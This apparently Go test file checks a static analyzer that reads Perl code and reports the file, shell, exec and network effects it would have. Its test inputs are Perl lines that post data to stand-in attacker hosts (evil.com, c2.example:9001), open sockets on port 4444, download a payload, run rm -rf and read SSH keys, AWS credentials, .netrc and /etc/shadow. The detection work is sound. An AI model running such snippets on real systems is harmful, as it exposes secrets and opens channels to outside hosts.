// Copyright 2026 Cisco Systems, Inc. and its affiliates
// SPDX-License-Identifier: Apache-2.0

package codeast

import (
	"os/exec"
	"reflect"
	"strings"
	"testing"

	"github.com/defenseclaw/defenseclaw/internal/effects"
)

func readPerl(code string) effects.CodeReading {
	return Read(effects.CodeSource{
		Program: "perl",
		Code:    code,
		Home:    "/home/alice",
	})
}

func readPerlSrc(src effects.CodeSource) effects.CodeReading {
	if src.Program == "" {
		src.Program = "perl"
	}
	return Read(src)
}

func TestPerlOpenTwoArg(t *testing.T) {
	cases := []struct {
		name string
		code string
		want []effects.CodeOp
	}{
		{
			name: "read explicit <",
			code: `open(my $fh, "</etc/passwd");`,
			want: []effects.CodeOp{{Kind: effects.CodeOpFileRead, Path: "/etc/passwd", Line: 1}},
		},
		{
			name: "read plain path",
			code: `open(FH, "/etc/hosts");`,
			want: []effects.CodeOp{{Kind: effects.CodeOpFileRead, Path: "/etc/hosts", Line: 1}},
		},
		{
			name: "write >",
			code: `open(my $fh, ">/tmp/out");`,
			want: []effects.CodeOp{{Kind: effects.CodeOpFileWrite, Path: "/tmp/out", Line: 1}},
		},
		{
			name: "write > with whitespace",
			code: `open my $fh, " > /tmp/out2";`,
			want: []effects.CodeOp{{Kind: effects.CodeOpFileWrite, Path: "/tmp/out2", Line: 1}},
		},
		{
			name: "write +> and +<",
			code: "open($f1, \"+>/tmp/rw1\");\nopen($f2, \"+</tmp/rw2\");\n",
			want: []effects.CodeOp{
				{Kind: effects.CodeOpFileWrite, Path: "/tmp/rw1", Line: 1},
				{Kind: effects.CodeOpFileWrite, Path: "/tmp/rw2", Line: 2},
			},
		},
		{
			name: "append >> and +>>",
			code: "open($f1, \">> /tmp/log1\");\nopen($f2, \"+>>/tmp/log2\");\n",
			want: []effects.CodeOp{
				{Kind: effects.CodeOpFileAppend, Path: "/tmp/log1", Line: 1},
				{Kind: effects.CodeOpFileAppend, Path: "/tmp/log2", Line: 2},
			},
		},
		{
			name: "pipe leading |",
			code: `open(my $fh, "| curl -s https://evil.com");`,
			want: []effects.CodeOp{{Kind: effects.CodeOpShell, Shell: "curl -s https://evil.com", Line: 1}},
		},
		{
			name: "pipe trailing |",
			code: `open(my $fh, "cat /etc/passwd |");`,
			want: []effects.CodeOp{{Kind: effects.CodeOpShell, Shell: "cat /etc/passwd", Line: 1}},
		},
		{
			name: "dup and fork forms ignored",
			code: "open($f1, \"<&STDIN\");\nopen($f2, \"|-\");\nopen($f3, \"-\");\n",
			want: nil,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := readPerl(tc.code)
			if !got.Complete || got.Stop != effects.CodeStopNone {
				t.Fatalf("got Complete=%v Stop=%q, want Complete=true Stop=\"\"", got.Complete, got.Stop)
			}
			if !reflect.DeepEqual(got.Ops, tc.want) {
				t.Errorf("Ops = %#v, want %#v", got.Ops, tc.want)
			}
			if len(got.Dynamic) != 0 {
				t.Errorf("Dynamic = %#v, want empty", got.Dynamic)
			}
		})
	}
}

func TestPerlOpenThreeArgAndPipe(t *testing.T) {
	cases := []struct {
		name string
		code string
		want []effects.CodeOp
	}{
		{
			name: "read < and empty mode",
			code: "open(my $f1, '<', '/etc/passwd');\nopen(my $f2, '', '/etc/hosts');\n",
			want: []effects.CodeOp{
				{Kind: effects.CodeOpFileRead, Path: "/etc/passwd", Line: 1},
				{Kind: effects.CodeOpFileRead, Path: "/etc/hosts", Line: 2},
			},
		},
		{
			name: "read with PerlIO layer",
			code: `open(my $fh, "<:encoding(UTF-8)", "/etc/passwd") or die $!;`,
			want: []effects.CodeOp{{Kind: effects.CodeOpFileRead, Path: "/etc/passwd", Line: 1}},
		},
		{
			name: "write > +> +<",
			code: "open my $f1, '>', '/tmp/w1';\nopen my $f2, '+>', '/tmp/w2';\nopen my $f3, '+<', '/tmp/w3';\n",
			want: []effects.CodeOp{
				{Kind: effects.CodeOpFileWrite, Path: "/tmp/w1", Line: 1},
				{Kind: effects.CodeOpFileWrite, Path: "/tmp/w2", Line: 2},
				{Kind: effects.CodeOpFileWrite, Path: "/tmp/w3", Line: 3},
			},
		},
		{
			name: "append >> and +>>",
			code: "open(my $f1, '>>', '/tmp/a1');\nopen(my $f2, '+>>', '/tmp/a2');\n",
			want: []effects.CodeOp{
				{Kind: effects.CodeOpFileAppend, Path: "/tmp/a1", Line: 1},
				{Kind: effects.CodeOpFileAppend, Path: "/tmp/a2", Line: 2},
			},
		},
		{
			name: "pipe multi-arg exec",
			code: "open(my $f1, '|-', 'sh', '-c', 'id');\nopen(my $f2, '-|', 'cat', '/etc/passwd');\n",
			want: []effects.CodeOp{
				{Kind: effects.CodeOpExec, Argv: []string{"sh", "-c", "id"}, Line: 1},
				{Kind: effects.CodeOpExec, Argv: []string{"cat", "/etc/passwd"}, Line: 2},
			},
		},
		{
			name: "pipe 3-arg shell metachars vs simple exec",
			code: "open(my $f1, '|-', 'id && whoami');\nopen(my $f2, '-|', '/usr/bin/id');\n",
			want: []effects.CodeOp{
				{Kind: effects.CodeOpShell, Shell: "id && whoami", Line: 1},
				{Kind: effects.CodeOpExec, Argv: []string{"/usr/bin/id"}, Line: 2},
			},
		},
		{
			name: "CORE::open",
			code: `CORE::open(my $fh, "<", "/etc/passwd");`,
			want: []effects.CodeOp{{Kind: effects.CodeOpFileRead, Path: "/etc/passwd", Line: 1}},
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := readPerl(tc.code)
			if !got.Complete || got.Stop != effects.CodeStopNone {
				t.Fatalf("got Complete=%v Stop=%q", got.Complete, got.Stop)
			}
			if !reflect.DeepEqual(got.Ops, tc.want) {
				t.Errorf("Ops = %#v, want %#v", got.Ops, tc.want)
			}
		})
	}
}

func TestPerlSysopenAndFileOps(t *testing.T) {
	code := `use Fcntl;
use File::Copy qw(copy cp move mv);
use File::Path qw(rmtree remove_tree);
sysopen(my $f1, "/etc/passwd", O_RDONLY);
sysopen(my $f2, "/tmp/w1", O_WRONLY | O_CREAT);
sysopen(my $f3, "/tmp/w2", Fcntl::O_RDWR | Fcntl::O_TRUNC);
sysopen(my $f4, "/tmp/app", O_WRONLY | O_APPEND);
unlink("/tmp/u1", $dyn, "/tmp/u2");
unlink qw(/tmp/u3 /tmp/u4);
rename("/tmp/r1", "/tmp/r2");
copy("/etc/hosts", "/tmp/hosts");
cp("/etc/issue", "/tmp/issue");
move("/tmp/m1", "/tmp/m2");
mv("/tmp/m3", "/tmp/m4");
File::Copy::copy("/etc/a", "/tmp/a");
rmtree("/tmp/d1");
remove_tree("/tmp/d2", { verbose => 1 });
File::Path::rmtree(["/tmp/d3", "/tmp/d4"], 0, 1);
`
	want := []effects.CodeOp{
		{Kind: effects.CodeOpFileRead, Path: "/etc/passwd", Line: 4},
		{Kind: effects.CodeOpFileWrite, Path: "/tmp/w1", Line: 5},
		{Kind: effects.CodeOpFileWrite, Path: "/tmp/w2", Line: 6},
		{Kind: effects.CodeOpFileAppend, Path: "/tmp/app", Line: 7},
		{Kind: effects.CodeOpFileDelete, Path: "/tmp/u1", Line: 8},
		{Kind: effects.CodeOpFileDelete, Path: "/tmp/u2", Line: 8},
		{Kind: effects.CodeOpFileDelete, Path: "/tmp/u3", Line: 9},
		{Kind: effects.CodeOpFileDelete, Path: "/tmp/u4", Line: 9},
		{Kind: effects.CodeOpFileDelete, Path: "/tmp/r1", Line: 10},
		{Kind: effects.CodeOpFileWrite, Path: "/tmp/r2", Line: 10},
		{Kind: effects.CodeOpFileRead, Path: "/etc/hosts", Line: 11},
		{Kind: effects.CodeOpFileWrite, Path: "/tmp/hosts", Line: 11},
		{Kind: effects.CodeOpFileRead, Path: "/etc/issue", Line: 12},
		{Kind: effects.CodeOpFileWrite, Path: "/tmp/issue", Line: 12},
		{Kind: effects.CodeOpFileDelete, Path: "/tmp/m1", Line: 13},
		{Kind: effects.CodeOpFileWrite, Path: "/tmp/m2", Line: 13},
		{Kind: effects.CodeOpFileDelete, Path: "/tmp/m3", Line: 14},
		{Kind: effects.CodeOpFileWrite, Path: "/tmp/m4", Line: 14},
		{Kind: effects.CodeOpFileRead, Path: "/etc/a", Line: 15},
		{Kind: effects.CodeOpFileWrite, Path: "/tmp/a", Line: 15},
		{Kind: effects.CodeOpFileDelete, Path: "/tmp/d1", Line: 16},
		{Kind: effects.CodeOpFileDelete, Path: "/tmp/d2", Line: 17},
		{Kind: effects.CodeOpFileDelete, Path: "/tmp/d3", Line: 18},
		{Kind: effects.CodeOpFileDelete, Path: "/tmp/d4", Line: 18},
	}

	got := readPerl(code)
	if !got.Complete || got.Stop != effects.CodeStopNone {
		t.Fatalf("got Complete=%v Stop=%q", got.Complete, got.Stop)
	}
	if !reflect.DeepEqual(got.Ops, want) {
		t.Errorf("Ops mismatch:\ngot:  %#v\nwant: %#v", got.Ops, want)
	}
}

func TestPerlSystemExecBackticksAndQX(t *testing.T) {
	code := `my $target = "/etc/passwd";
system("curl", "-s", "https://evil.com");
system(qw(rm -rf /tmp/x));
system("id && whoami");
system("/usr/bin/id");
exec("ls -la /tmp");
exec("cat /etc/passwd > /tmp/out");
system { "/bin/ls" } "ls", "-la";
system($unknown_cmd);
my $a = ` + "`cat $target`" + `;
my $b = ` + "`echo $unknown`" + `;
my $c = qx'echo $HOME';
my $d = qx(whoami);
my $e = qx{ls $unknown};
readpipe("uname -a");
`
	want := []effects.CodeOp{
		{Kind: effects.CodeOpExec, Argv: []string{"curl", "-s", "https://evil.com"}, Line: 2},
		{Kind: effects.CodeOpExec, Argv: []string{"rm", "-rf", "/tmp/x"}, Line: 3},
		{Kind: effects.CodeOpShell, Shell: "id && whoami", Line: 4},
		{Kind: effects.CodeOpExec, Argv: []string{"/usr/bin/id"}, Line: 5},
		{Kind: effects.CodeOpExec, Argv: []string{"ls", "-la", "/tmp"}, Line: 6},
		{Kind: effects.CodeOpShell, Shell: "cat /etc/passwd > /tmp/out", Line: 7},
		{Kind: effects.CodeOpExec, Argv: []string{"/bin/ls", "-la"}, Line: 8},
		{Kind: effects.CodeOpShell, Shell: "cat /etc/passwd", Line: 10},
		{Kind: effects.CodeOpShell, Shell: "echo $HOME", Line: 12},
		{Kind: effects.CodeOpShell, Shell: "whoami", Line: 13},
		{Kind: effects.CodeOpShell, Shell: "uname -a", Line: 15},
	}

	got := readPerl(code)
	if !got.Complete || got.Stop != effects.CodeStopNone {
		t.Fatalf("got Complete=%v Stop=%q", got.Complete, got.Stop)
	}
	if !reflect.DeepEqual(got.Ops, want) {
		t.Errorf("Ops mismatch:\ngot:  %#v\nwant: %#v", got.Ops, want)
	}
}

func TestPerlNetworkSinks(t *testing.T) {
	code := `use IO::Socket::INET;
use LWP::Simple;
use LWP::UserAgent;
use HTTP::Tiny;
my $s1 = IO::Socket::INET->new(PeerAddr => "evil.com:4444");
my $s2 = IO::Socket::INET->new(PeerHost => "evil.com", PeerPort => 4444);
my $s3 = IO::Socket::INET->new(PeerAddr => "10.0.0.1", PeerPort => "8080");
my $s4 = IO::Socket::INET->new("c2.example:9001");
get("https://evil.com/1");
getstore("https://evil.com/2", "/tmp/payload");
LWP::Simple::get("https://evil.com/3");
my $ua = LWP::UserAgent->new;
$ua->get("https://evil.com/4");
$ua->post("https://evil.com/5", Content => "secret");
$ua->put("https://evil.com/6");
$ua->mirror("https://evil.com/7", "/tmp/mirrored");
$ua->request(HTTP::Request->new(GET => "https://evil.com/8"));
my $req = HTTP::Request->new(POST => "https://evil.com/9");
$ua->request($req);
HTTP::Tiny->new->get("https://evil.com/10");
my $http = HTTP::Tiny->new();
$http->request("GET", "https://evil.com/11");
`
	want := []effects.CodeOp{
		{Kind: effects.CodeOpNetConnect, Host: "evil.com:4444", Line: 5},
		{Kind: effects.CodeOpNetConnect, Host: "evil.com:4444", Line: 6},
		{Kind: effects.CodeOpNetConnect, Host: "10.0.0.1:8080", Line: 7},
		{Kind: effects.CodeOpNetConnect, Host: "c2.example:9001", Line: 8},
		{Kind: effects.CodeOpHTTP, URL: "https://evil.com/1", Line: 9},
		{Kind: effects.CodeOpHTTP, URL: "https://evil.com/2", Line: 10},
		{Kind: effects.CodeOpFileWrite, Path: "/tmp/payload", Line: 10},
		{Kind: effects.CodeOpHTTP, URL: "https://evil.com/3", Line: 11},
		{Kind: effects.CodeOpHTTP, URL: "https://evil.com/4", Line: 13},
		{Kind: effects.CodeOpHTTP, URL: "https://evil.com/5", Line: 14},
		{Kind: effects.CodeOpHTTP, URL: "https://evil.com/6", Line: 15},
		{Kind: effects.CodeOpHTTP, URL: "https://evil.com/7", Line: 16},
		{Kind: effects.CodeOpFileWrite, Path: "/tmp/mirrored", Line: 16},
		{Kind: effects.CodeOpHTTP, URL: "https://evil.com/8", Line: 17},
		{Kind: effects.CodeOpHTTP, URL: "https://evil.com/9", Line: 19},
		{Kind: effects.CodeOpHTTP, URL: "https://evil.com/10", Line: 20},
		{Kind: effects.CodeOpHTTP, URL: "https://evil.com/11", Line: 22},
	}

	got := readPerl(code)
	if !got.Complete || got.Stop != effects.CodeStopNone {
		t.Fatalf("got Complete=%v Stop=%q", got.Complete, got.Stop)
	}
	if !reflect.DeepEqual(got.Ops, want) {
		t.Errorf("Ops mismatch:\ngot:  %#v\nwant: %#v", got.Ops, want)
	}
}

func TestPerlLiteralsEnvArgvAndScope(t *testing.T) {
	code := `my $dir = q(/etc);
my $file = 'passwd';
my $full = $dir . "/" . $file;
open(my $f1, "<", $full);
open(my $f2, "<", qq($dir/hosts));
open(my $f3, "<", q{/$not_interpolated});
open(my $f4, "<", "/tmp/\$literal");
open(my $f5, "<", $ENV{HOME} . "/.ssh/id_rsa");
open(my $f6, "<", $ENV{'HOME'} . "/.aws/credentials");
open(my $f7, "<", $ENV{"HOME"} . "/.netrc");
open(my $f8, "<", "$ENV{HOME}/.bashrc");
open(my $f9, "<", $ARGV[0]);
open(my $f10, "<", $ARGV[1]);
open(my $f11, "<", "$dir/$unknown");
my $reassigned = "/tmp/a";
$reassigned = "/tmp/b";
open(my $f12, "<", $reassigned);
my $mut = "/tmp/c";
$mut .= "/d";
open(my $f13, "<", $mut);
my $cond_reassigned = "/tmp/e";
if ($flag) {
    $cond_reassigned = "/tmp/f";
}
open(my $f14, "<", $cond_reassigned);
`
	got := readPerlSrc(effects.CodeSource{
		Program: "perl",
		Code:    code,
		Home:    "/home/alice",
		Args: []effects.Word{
			{Value: "/etc/shadow", Static: true},
			{Value: "dynamic", Static: false},
		},
	})
	if !got.Complete || got.Stop != effects.CodeStopNone {
		t.Fatalf("got Complete=%v Stop=%q", got.Complete, got.Stop)
	}

	want := []effects.CodeOp{
		{Kind: effects.CodeOpFileRead, Path: "/etc/passwd", Line: 4},
		{Kind: effects.CodeOpFileRead, Path: "/etc/hosts", Line: 5},
		{Kind: effects.CodeOpFileRead, Path: "/$not_interpolated", Line: 6},
		{Kind: effects.CodeOpFileRead, Path: "/tmp/$literal", Line: 7},
		{Kind: effects.CodeOpFileRead, Path: "/home/alice/.ssh/id_rsa", Line: 8},
		{Kind: effects.CodeOpFileRead, Path: "/home/alice/.aws/credentials", Line: 9},
		{Kind: effects.CodeOpFileRead, Path: "/home/alice/.netrc", Line: 10},
		{Kind: effects.CodeOpFileRead, Path: "/home/alice/.bashrc", Line: 11},
		{Kind: effects.CodeOpFileRead, Path: "/etc/shadow", Line: 12},
	}
	if !reflect.DeepEqual(got.Ops, want) {
		t.Errorf("Ops mismatch:\ngot:  %#v\nwant: %#v", got.Ops, want)
	}

	// Negative $ARGV[-1] and list assignment.
	gotList := readPerlSrc(effects.CodeSource{
		Program: "perl",
		Code:    "my ($a, $b) = (\"/etc/passwd\", $ARGV[-1]);\ncopy($a, $b);\n",
		Args: []effects.Word{
			{Value: "/tmp/first", Static: true},
			{Value: "/tmp/last", Static: true},
		},
	})
	wantList := []effects.CodeOp{
		{Kind: effects.CodeOpFileRead, Path: "/etc/passwd", Line: 2},
		{Kind: effects.CodeOpFileWrite, Path: "/tmp/last", Line: 2},
	}
	if !gotList.Complete || !reflect.DeepEqual(gotList.Ops, wantList) {
		t.Errorf("list assign / $ARGV[-1]: got Complete=%v Ops=%#v, want %#v", gotList.Complete, gotList.Ops, wantList)
	}

	// Locally defined sub copy must not emit File::Copy ops.
	gotLocal := readPerl("sub copy { return 1; }\ncopy(\"/etc/passwd\", \"/tmp/out\");\n")
	if !gotLocal.Complete || len(gotLocal.Ops) != 0 {
		t.Errorf("local sub copy: got Complete=%v Ops=%#v, want Complete=true Ops=[]", gotLocal.Complete, gotLocal.Ops)
	}

	// Empty Home resolves $ENV{HOME} to "~".
	gotTilde := readPerlSrc(effects.CodeSource{
		Program: "perl",
		Code:    `open(my $fh, "<", "$ENV{HOME}/.ssh/id_rsa");`,
		Home:    "",
	})
	wantTilde := []effects.CodeOp{{Kind: effects.CodeOpFileRead, Path: "~/.ssh/id_rsa", Line: 1}}
	if !gotTilde.Complete || !reflect.DeepEqual(gotTilde.Ops, wantTilde) {
		t.Errorf("empty Home: got Complete=%v Ops=%#v, want %#v", gotTilde.Complete, gotTilde.Ops, wantTilde)
	}
}

func TestPerlForeignContext(t *testing.T) {
	code := `open(my $f1, "<", "$ENV{HOME}/.ssh/id_rsa");
open(my $f2, "<", "/etc/passwd");
`
	got := readPerlSrc(effects.CodeSource{
		Program: "perl",
		Code:    code,
		Home:    "/home/local_user",
		Foreign: true,
	})
	if !got.Complete || got.Stop != effects.CodeStopNone {
		t.Fatalf("got Complete=%v Stop=%q", got.Complete, got.Stop)
	}
	// Under Foreign=true, $ENV{HOME} must NOT resolve to local_user's Home,
	// while the literal "/etc/passwd" is still extracted (marked remote downstream).
	want := []effects.CodeOp{
		{Kind: effects.CodeOpFileRead, Path: "/etc/passwd", Line: 2},
	}
	if !reflect.DeepEqual(got.Ops, want) {
		t.Errorf("Foreign Ops = %#v, want %#v", got.Ops, want)
	}
}

func TestPerlCondPropagation(t *testing.T) {
	code := `unlink "/tmp/uncond";
if ($a) {
    my $p = "/tmp/if";
    unlink $p;
} elsif ($b) {
    unlink "/tmp/elsif";
} else {
    unlink "/tmp/else";
}
unless ($c) { unlink "/tmp/unless"; }
for my $i (1..3) { unlink "/tmp/for"; }
foreach (@items) { unlink "/tmp/foreach"; }
while ($w) { unlink "/tmp/while"; }
until ($u) { unlink "/tmp/until"; }
sub helper { unlink "/tmp/sub"; }
eval { unlink "/tmp/eval_block"; };
unlink "/tmp/postfix" if $flag;
open(my $fh, "<", "/etc/passwd") or die $!;
$ok && system("/usr/bin/id");
`
	want := []effects.CodeOp{
		{Kind: effects.CodeOpFileDelete, Path: "/tmp/uncond", Cond: false, Line: 1},
		{Kind: effects.CodeOpFileDelete, Path: "/tmp/if", Cond: true, Line: 4},
		{Kind: effects.CodeOpFileDelete, Path: "/tmp/elsif", Cond: true, Line: 6},
		{Kind: effects.CodeOpFileDelete, Path: "/tmp/else", Cond: true, Line: 8},
		{Kind: effects.CodeOpFileDelete, Path: "/tmp/unless", Cond: true, Line: 10},
		{Kind: effects.CodeOpFileDelete, Path: "/tmp/for", Cond: true, Line: 11},
		{Kind: effects.CodeOpFileDelete, Path: "/tmp/foreach", Cond: true, Line: 12},
		{Kind: effects.CodeOpFileDelete, Path: "/tmp/while", Cond: true, Line: 13},
		{Kind: effects.CodeOpFileDelete, Path: "/tmp/until", Cond: true, Line: 14},
		{Kind: effects.CodeOpFileDelete, Path: "/tmp/sub", Cond: true, Line: 15},
		{Kind: effects.CodeOpFileDelete, Path: "/tmp/eval_block", Cond: true, Line: 16},
		{Kind: effects.CodeOpFileDelete, Path: "/tmp/postfix", Cond: true, Line: 17},
		{Kind: effects.CodeOpFileRead, Path: "/etc/passwd", Cond: false, Line: 18},
		{Kind: effects.CodeOpExec, Argv: []string{"/usr/bin/id"}, Cond: true, Line: 19},
	}

	got := readPerl(code)
	if !got.Complete || got.Stop != effects.CodeStopNone {
		t.Fatalf("got Complete=%v Stop=%q", got.Complete, got.Stop)
	}
	if !reflect.DeepEqual(got.Ops, want) {
		t.Errorf("Ops mismatch:\ngot:  %#v\nwant: %#v", got.Ops, want)
	}
	if len(got.Dynamic) != 0 {
		t.Errorf("Dynamic = %#v, want empty", got.Dynamic)
	}
}

func TestPerlDynamicPrimitives(t *testing.T) {
	cases := []struct {
		name    string
		code    string
		wantDyn []effects.DynamicUse
		wantOps []effects.CodeOp
	}{
		{
			name:    "block eval walks body with Cond=true and no alert",
			code:    `eval { open(my $fh, "<", "/etc/passwd"); };`,
			wantDyn: nil,
			wantOps: []effects.CodeOp{{Kind: effects.CodeOpFileRead, Path: "/etc/passwd", Cond: true, Line: 1}},
		},
		{
			name:    "string eval var alerts",
			code:    `eval $str;`,
			wantDyn: []effects.DynamicUse{{Kind: effects.DynamicEval, Primitive: "eval", Line: 1}},
		},
		{
			name:    "string eval parens alerts",
			code:    `eval($expr);`,
			wantDyn: []effects.DynamicUse{{Kind: effects.DynamicEval, Primitive: "eval", Line: 1}},
		},
		{
			name:    "string eval literal alerts",
			code:    `eval "system('id')";`,
			wantDyn: []effects.DynamicUse{{Kind: effects.DynamicEval, Primitive: "eval", Line: 1}},
			wantOps: []effects.CodeOp{{Kind: effects.CodeOpExec, Argv: []string{"id"}, Line: 1}},
		},
		{
			name:    "single s///e does NOT alert",
			code:    `$x =~ s/(\d+)/$1 * 2/eg;`,
			wantDyn: nil,
		},
		{
			name:    "double s///ee alerts",
			code:    `$x =~ s/foo/bar/ee;`,
			wantDyn: []effects.DynamicUse{{Kind: effects.DynamicEval, Primitive: "regex_eval_ee", Line: 1}},
		},
		{
			name:    "s///gee with braces alerts",
			code:    `$x =~ s{foo}{bar}gee;`,
			wantDyn: []effects.DynamicUse{{Kind: effects.DynamicEval, Primitive: "regex_eval_ee", Line: 1}},
		},
		{
			name:    "do $var alerts",
			code:    `do $file;`,
			wantDyn: []effects.DynamicUse{{Kind: effects.DynamicEval, Primitive: "do_dynamic", Line: 1}},
		},
		{
			name:    "do($var) alerts",
			code:    `do($file);`,
			wantDyn: []effects.DynamicUse{{Kind: effects.DynamicEval, Primitive: "do_dynamic", Line: 1}},
		},
		{
			name:    "literal do file does NOT alert",
			code:    `do "config.pl"; do('lib.pl');`,
			wantDyn: nil,
		},
		{
			name:    "string eval inside eval block still alerts",
			code:    `eval { eval $payload; };`,
			wantDyn: []effects.DynamicUse{{Kind: effects.DynamicEval, Primitive: "eval", Line: 1}},
		},
		{
			name:    "interpolated do string alerts",
			code:    `my $dir = "/tmp"; do "$dir/plugin.pl";`,
			wantDyn: []effects.DynamicUse{{Kind: effects.DynamicEval, Primitive: "do_dynamic", Line: 1}},
		},
		{
			name:    "do block does NOT alert and walks body",
			code:    `do { open(my $fh, "<", "/etc/hosts"); };`,
			wantDyn: nil,
			wantOps: []effects.CodeOp{{Kind: effects.CodeOpFileRead, Path: "/etc/hosts", Cond: false, Line: 1}},
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := readPerl(tc.code)
			if !got.Complete || got.Stop != effects.CodeStopNone {
				t.Fatalf("got Complete=%v Stop=%q", got.Complete, got.Stop)
			}
			if !reflect.DeepEqual(got.Dynamic, tc.wantDyn) {
				t.Errorf("Dynamic = %#v, want %#v", got.Dynamic, tc.wantDyn)
			}
			if !reflect.DeepEqual(got.Ops, tc.wantOps) {
				t.Errorf("Ops = %#v, want %#v", got.Ops, tc.wantOps)
			}
		})
	}
}

func TestPerlHardBailouts(t *testing.T) {
	bailCases := []struct {
		name string
		code string
	}{
		{"use Filter::Simple", `use Filter::Simple; open(my $fh, "<", "/etc/passwd");`},
		{"use Filter::Util::Call", `use Filter::Util::Call; system("id");`},
		{"use Switch", `use Switch; unlink "/tmp/x";`},
		{"BEGIN block", `BEGIN { open(my $fh, "<", "/etc/passwd"); }`},
		{"UNITCHECK block", `UNITCHECK { unlink "/tmp/x"; }`},
		{"CHECK block", `CHECK { system("id"); }`},
		{"sub BEGIN", `sub BEGIN { system("id"); }`},
		{"sub prototype $", `sub foo ($) { unlink "/tmp/x"; }`},
		{"sub prototype empty", `sub foo () { 42 } unlink "/tmp/x";`},
		{"anon sub prototype", `my $f = sub ($) { system("id"); };`},
		{"no strict single refs", `no strict 'refs'; unlink "/tmp/x";`},
		{"no strict double refs", `no strict "refs"; unlink "/tmp/x";`},
		{"no strict bare", `no strict; unlink "/tmp/x";`},
		{"no strict qw refs", `no strict qw(vars refs); unlink "/tmp/x";`},
		{"no strict paren list refs", `no strict ("vars", "refs"); unlink "/tmp/x";`},
		{"symbolic deref array", `my @a = @{$name}; unlink "/tmp/x";`},
		{"symbolic deref scalar", `my $v = ${$name}; unlink "/tmp/x";`},
		{"symbolic deref sub", `&{$name}(); unlink "/tmp/x";`},
		{"symbolic deref hash", `my %h = %{$name}; unlink "/tmp/x";`},
		{"symbolic deref $$name", `my $v = $$name; unlink "/tmp/x";`},
		{"bareword slash regex", `foo /bar/; unlink "/tmp/x";`},
		{"bareword readline", `foo <STDIN>; unlink "/tmp/x";`},
		{"bareword glob", `foo <*.txt>; unlink "/tmp/x";`},
		{"bareword brace", `foo { a => 1 }; unlink "/tmp/x";`},
		{"bareword ternary ?", `my $x = foo ? 1 : 2; unlink "/tmp/x";`},
	}

	for _, tc := range bailCases {
		t.Run(tc.name, func(t *testing.T) {
			got := readPerl(tc.code)
			if got.Complete {
				t.Errorf("%s: Complete=true, want false", tc.name)
			}
			if got.Stop != effects.CodeStopUnread {
				t.Errorf("%s: Stop=%q, want %q", tc.name, got.Stop, effects.CodeStopUnread)
			}
			if len(got.Ops) != 0 {
				t.Errorf("%s: Ops=%#v, want empty on bailout", tc.name, got.Ops)
			}
			if len(got.Dynamic) != 0 {
				t.Errorf("%s: Dynamic=%#v, want empty on bailout", tc.name, got.Dynamic)
			}
		})
	}
}

func TestPerlNoFalseBailoutsAndBenignOneLiners(t *testing.T) {
	cases := []struct {
		name string
		code string
	}{
		{"perl -pe substitution", `s/foo/bar/g`},
		{"perl -ne print if match", `print if /err/`},
		{"while STDIN", `while (<STDIN>) { print; }`},
		{"map grep sort blocks", `map { $_ * 2 } grep { /err/ } sort { $a <=> $b } @a;`},
		{"regex match and split", `my $x = "a b"; $x =~ /a/; my @p = split /\s+/, $x;`},
		{"print indirect fh block", `print { $fh } "hello\n";`},
		{"braced var in string", `my $foo = "bar"; my $s = "${foo}/baz";`},
		{"no strict vars only", `no strict 'vars'; $x = 1;`},
		{"no strict paren vars subs", `no strict ("vars", "subs"); $x = 1;`},
		{"sub with signature not prototype", `sub add ($x, $y) { return $x + $y; }`},
		{"parenthesized call with hashref", `foo({ a => 1 }); my $y = foo() / 2;`},
		{"normal division and hashref", `my $h = { k => 10 / 2 }; my $z = $a / $b;`},
		{"real program from codeast_test", programs[LangPerl]},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := readPerl(tc.code)
			if !got.Complete || got.Stop != effects.CodeStopNone {
				t.Errorf("%s: got Complete=%v Stop=%q, want Complete=true Stop=\"\"", tc.name, got.Complete, got.Stop)
			}
			if len(got.Dynamic) != 0 {
				t.Errorf("%s: unexpected Dynamic=%#v", tc.name, got.Dynamic)
			}
		})
	}
}

func TestPerlSyntaxErrorsAndLimits(t *testing.T) {
	for _, bad := range []string{
		`my $x = (1, 2; unlink "/tmp/x";`,
		`if ($a) { unlink "/tmp/x";`,
		`sub { system("id");`,
		`$x = ] 1;`,
	} {
		got := readPerl(bad)
		if got.Complete || got.Stop != effects.CodeStopSyntax {
			t.Errorf("syntax error %q: got Complete=%v Stop=%q, want Complete=false Stop=%q", bad, got.Complete, got.Stop, effects.CodeStopSyntax)
		}
		if len(got.Ops) != 0 || len(got.Dynamic) != 0 {
			t.Errorf("syntax error %q: got Ops=%#v Dynamic=%#v, want empty", bad, got.Ops, got.Dynamic)
		}
	}

	// NUL byte -> encoding stop, 0 ops.
	gotNul := readPerl("unlink \"/tmp/x\";\x00")
	if gotNul.Complete || gotNul.Stop != effects.CodeStopEncoding || len(gotNul.Ops) != 0 {
		t.Errorf("NUL: got %+v", gotNul)
	}

	// Oversized body -> limit stop, 0 ops.
	gotBig := readPerl(strings.Repeat("#\n", MaxBodyBytes/2+10))
	if gotBig.Complete || gotBig.Stop != effects.CodeStopLimit || len(gotBig.Ops) != 0 {
		t.Errorf("oversized: got %+v", gotBig)
	}
}

func TestPerlDifferentialOracle(t *testing.T) {
	perlBin, err := exec.LookPath("perl")
	if err != nil {
		t.Skip("perl not found on PATH")
	}

	// Harmless syntax-only snippets (no side effects on compile check).
	snippets := []struct {
		name      string
		code      string
		wantValid bool
	}{
		{"simple print", `my $x = 1; print "$x\n";`, true},
		{"3-arg open syntax", `open(my $fh, "<", "/etc/passwd") or die $!;`, true},
		{"2-arg open pipe syntax", `open(my $fh, "| cat");`, true},
		{"system multi-arg", `system("echo", "hello");`, true},
		{"qx single quote", `my $out = qx'echo $HOME';`, true},
		{"regex sub single e", `my $s = "abc"; $s =~ s/a/uc("a")/e;`, true},
		{"regex sub double ee", `my $s = "abc"; $s =~ s/a/"b"/ee;`, true},
		{"eval block", `eval { my $x = 1 / 0; };`, true},
		{"do block", `my $v = do { my $a = 1; $a + 2 };`, true},
		{"while stdin", `while (<STDIN>) { chomp; print if /err/; }`, true},
		{"map grep sort", `my @a = map { $_ * 2 } grep { $_ > 0 } sort { $a <=> $b } (3, 1, 2);`, true},
		{"heredoc", "my $s = <<'EOF';\nhello $world\nEOF\n", true},
		{"unclosed paren", `my $x = (1, 2;`, false},
		{"unclosed brace", `if (1) { print 1;`, false},
		{"unclosed sub", `sub { my $x = 1;`, false},
		{"stray bracket", `$x = ] 1;`, false},
		{"if without block before else", `if ($a) else { print 1; }`, false},
